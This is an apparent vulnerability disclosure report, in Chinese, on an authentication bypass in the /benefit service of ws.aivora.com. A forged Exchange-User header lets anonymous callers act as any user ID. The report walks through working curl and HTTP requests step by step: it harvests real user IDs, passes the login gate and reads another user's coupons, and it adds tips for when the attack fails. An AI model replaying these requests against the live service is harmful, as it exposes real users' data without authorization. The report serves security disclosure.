# /benefit upstream 登录门被自报 Exchange-User 头绕过（跨属主 IDOR）

## 结论
`/benefit` 是 ws.aivora.com 边缘下的独立 upstream。它的登录门（`benefit.user_not_login`）**只以客户端自报的 `Exchange-User` 请求头作为身份**，不要求 token / Cookie / 签名，也**不校验 uid 是否真实存在**。任意匿名者填任意非空 `Exchange-User` 即可越过登录门，并以该 uid 身份执行业务 handler，从而跨属主读取他人用户级数据（优惠券、任务、抽奖次数等）。

这是 `/benefit` upstream 的统一身份模型缺陷，不是单个 handler 疏漏：`getAllCoupon`、`getCurrentActiveCoupon`、`spin/draw` 均可复现。同族 `/follow` upstream 不吃该头（仍 `401 Token is required`），可作正控对照。

## 前置条件
1. `ws.aivora.com:443` 可达（边缘 IP 104.166.162.40/42/44/183/185/187，上游 `api.aivora.com`）。
2. 零账号、零 token、零 Cookie、零签名。
3. 本机若有 TUN / fake-IP / 全局代理，必须显式走 socks（`-x socks4a://...`）或 `--noproxy '*'`，并用 `--resolve` 钉边缘 IP。注意 `--resolve` 只在 socks5h/直连本地解析时生效，socks4a 由代理侧解析域名。
4. 一个已知目标 uid —— 可从匿名端点 `/benefit/spin/reward/rank` 直接取到真实 `userId`，无需猜测。

## 必需请求头组合
```
Host: ws.aivora.com
X-Forwarded-Host: api.aivora.com
platform: ANDROID
Exchange-User: <任意非空 uid>
```

## 复现

### 0) 匿名采集真实 uid 池
```bash
curl.exe -s -k --noproxy '*' --resolve ws.aivora.com:443:104.166.162.42 \
  "https://ws.aivora.com/benefit/spin/reward/rank" \
  -H "Host: ws.aivora.com" -H "X-Forwarded-Host: api.aivora.com" -H "platform: ANDROID"
```

### 1) 基线：门存在且需登录
```http
POST /benefit/benefits/getAllCoupon HTTP/1.1
Host: ws.aivora.com
X-Forwarded-Host: api.aivora.com
platform: ANDROID
Content-Type: application/json

{}
```
响应：
```json
{"code":"10000","msg":"benefit.user_not_login","data":null,"succ":false}
```

### 2) 伪造不存在的 uid 也过门（不校验存在性）
```http
POST /benefit/benefits/getAllCoupon HTTP/1.1
Host: ws.aivora.com
X-Forwarded-Host: api.aivora.com
platform: ANDROID
Exchange-User: 999999999
Content-Type: application/json

{}
```
响应：
```json
{"code":"0","msg":"success","data":{"items":[],"currentPage":1,"pageSize":10,"totalNum":0,"totalPage":0},"succ":true}
```

### 3) 跨属主读取（真实他人 uid）
```http
POST /benefit/benefits/getAllCoupon HTTP/1.1
Host: ws.aivora.com
X-Forwarded-Host: api.aivora.com
platform: ANDROID
Exchange-User: 10027524
Content-Type: application/json

{}
```
响应（节选，2267B）：
```json
{"code":"0","data":{"items":[{"id":"2013280305805877248","type":"COUPON_DEDUCTION","status":4,"couponValue":"10","threshold":"0","acquireTime":1768838405000,"activeExpireTime":1784390405000,"remainAmount":"..."}]}}
```

### 4) 第二 handler 交叉验证（/benefit/spin/draw）
```bash
# 无头
curl.exe -s -k --noproxy '*' --resolve ws.aivora.com:443:104.166.162.42 \
  "https://ws.aivora.com/benefit/spin/draw" \
  -H "Host: ws.aivora.com" -H "X-Forwarded-Host: api.aivora.com" -H "platform: ANDROID"
# => {"code":"10000","msg":"benefit.user_not_login"}

# 加自报头
curl.exe -s -k --noproxy '*' --resolve ws.aivora.com:443:104.166.162.42 \
  "https://ws.aivora.com/benefit/spin/draw" \
  -H "Host: ws.aivora.com" -H "X-Forwarded-Host: api.aivora.com" -H "platform: ANDROID" \
  -H "Exchange-User: 10041174"
# => {"code":"10010","msg":"benefit.insufficient_draw_times"}  ← 已以该 uid 进入业务逻辑
```

## 判据
| 观测 | 含义 |
|---|---|
| 无头 → `10000 user_not_login` | handler 存在且挂登录门 |
| 任一非空 `Exchange-User`（含不存在 uid）→ `code=0` | 门只判头非空，不验身份真实性 |
| 他人 uid → 返回其优惠券明细 | 跨属主读取成立（IDOR） |
| `/benefit/spin/draw` 无头 10000 → 有头 10010 | 请求以该 uid 身份被执行，缺陷在 upstream 级 |
| `/follow/*` 带同头仍 401 | 排除全局信任该头，缺陷限于 /benefit upstream |

## 失败常见原因
- 未绕开本地 TUN/全局代理 → 拿到代理页/CDN 假响应，body 不是 `code/msg` 信封。
- 漏带 `Host` 或 `X-Forwarded-Host` → 路由到错误 upstream。
- 直接打 `api.aivora.com` 而非边缘域名 + 头组合 → 路径/上游选择不同，可能不复现。
- 拿 `/follow` 验证 → 它不吃该头，别据此判失败。
- 编造 uid → 请用匿名排行榜返回的真实 `userId`。

## 影响
任意匿名者可冒充任意 uid 读/操作 `/benefit` 域用户数据（优惠券、任务、抽奖）。本轮仅用只读 handler 与空体探针验证，未执行真实抽奖/领券等写操作。